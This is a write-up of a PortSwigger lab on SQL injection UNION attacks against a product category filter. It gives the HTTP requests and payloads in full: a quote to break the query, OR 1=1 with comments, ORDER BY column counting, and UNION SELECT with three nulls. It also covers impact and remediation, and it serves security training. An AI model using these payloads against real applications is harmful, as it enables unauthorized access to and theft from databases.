# Lab: SQL injection UNION attack, determining the number of columns returned by the query
- **Lab Link:** [PortSwigger Academy](https://portswigger.net/web-security/learning-paths/sql-injection/sql-injection-determining-the-number-of-columns-required/sql-injection/union-attacks/lab-determine-number-of-columns)
- **Level:** Practitioner
- **Vulnerability:** SQL Injection (In-band / UNION Attack)
- **CWE:** [CWE-89: SQL Injection](https://cwe.mitre.org/data/definitions/89.html)
- **OWASP:** A03:2021 – Injection


---

## Lab Description
The application contains an SQL injection vulnerability in its product category filter. When a user selects a category, the backend executes an SQL query to retrieve items without validating input or using Parameterized Queries. The objective is to perform an SQL injection UNION attack to determine the number of columns returned by the query.

---

## 1. Analysis
- **Vulnerable Parameter:** `category` (GET `/filter?category=...`)
- **Predicted Backend Query:**
  ```sql
  SELECT * FROM products WHERE category = 'Gifts' ...;
  ```
- **Detection:**
  - Sending a single quote (`'`) breaks the query syntax and triggers an HTTP `500 Internal Server Error`.
  - Appending a comment sequence (`'-- -`) neutralizes the remainder of the query and returns an HTTP `200 OK`, confirming that the input is concatenated directly into the SQL query without proper sanitization.

---

## 2. Exploitation

### Step 1: Breaking the query structure
- **Request:**
  ```http
  GET /filter?category=C' HTTP/2
  ```
- **Result:** The server returns `500 Internal Server Error`, confirming an unhandled SQL syntax error caused by the unbalanced single quote.

![Step 1](images/step1.png)

### Step 2: Neutralizing the query with SQL comments
- **Request:**
  ```http
  GET /filter?category=C'+OR+1=1--+- HTTP/2
  ```
- **Result:** The server responds with `200 OK`. The comment characters successfully discarded the rest of the original query, confirming we have control over the SQL execution flow.

![Step 2](images/step2.png)

### Step 3: Injecting ORDER BY payloads to determine the number of columns
- **Payload:** `C'+ORDER+BY+1--+-` (incrementing 1, 2, 3, ...)
- **Injected Backend Query:**
  ```sql
  SELECT * FROM products WHERE category = 'C' ORDER BY 1 -- ' ...;
  ```
- **Request:**
  ```http
  GET /filter?category=C'+ORDER+BY+1--+- HTTP/2
  ```
- **Result:** The `ORDER BY` clause sorts results by the specified column index. Testing incrementally, payloads with `ORDER BY 1`, `ORDER BY 2`, and `ORDER BY 3` all returned `200 OK`. However, `ORDER BY 4` returned `500 Internal Server Error` (out of range). This confirms that the original query returns exactly **3 columns**.

![Step 3](images/step3.png)

### Step 4: Injecting UNION SELECT payload (Final Payload)
Since Step 3 confirmed that the original query returns 3 columns, we construct a `UNION SELECT` payload containing 3 `NULL` values to match the column count.
- **Payload:** `C'+UNION+SELECT+null,null,null--+-`
- **Injected Backend Query:**
  ```sql
  SELECT * FROM products WHERE category = 'C' UNION SELECT null,null,null -- ' ...;
  ```
- **Request:**
  ```http
  GET /filter?category=C'+UNION+SELECT+null,null,null--+- HTTP/2
  ```
- **Result:** The server responds with `200 OK`, and the lab is solved.

![Step 4](images/step4.png)

---

## 3. Impact
- **Database Reconnaissance:** An attacker can map the structure of backend SQL queries (such as column counts and data structures), establishing the necessary baseline for subsequent exploitation.
- **Data Exfiltration Risk:** Determining the column count enables an attacker to construct valid `UNION SELECT` queries to extract sensitive data from other tables across the database.

---

## 4. Remediation
- **Parameterized Queries (Prepared Statements):** Use parameterized queries instead of string concatenation to ensure user input is always treated strictly as literal data, never as executable SQL commands.
- **Input Validation:** Enforce an allow-list on the `category` parameter to accept only valid, pre-defined values before processing the query.
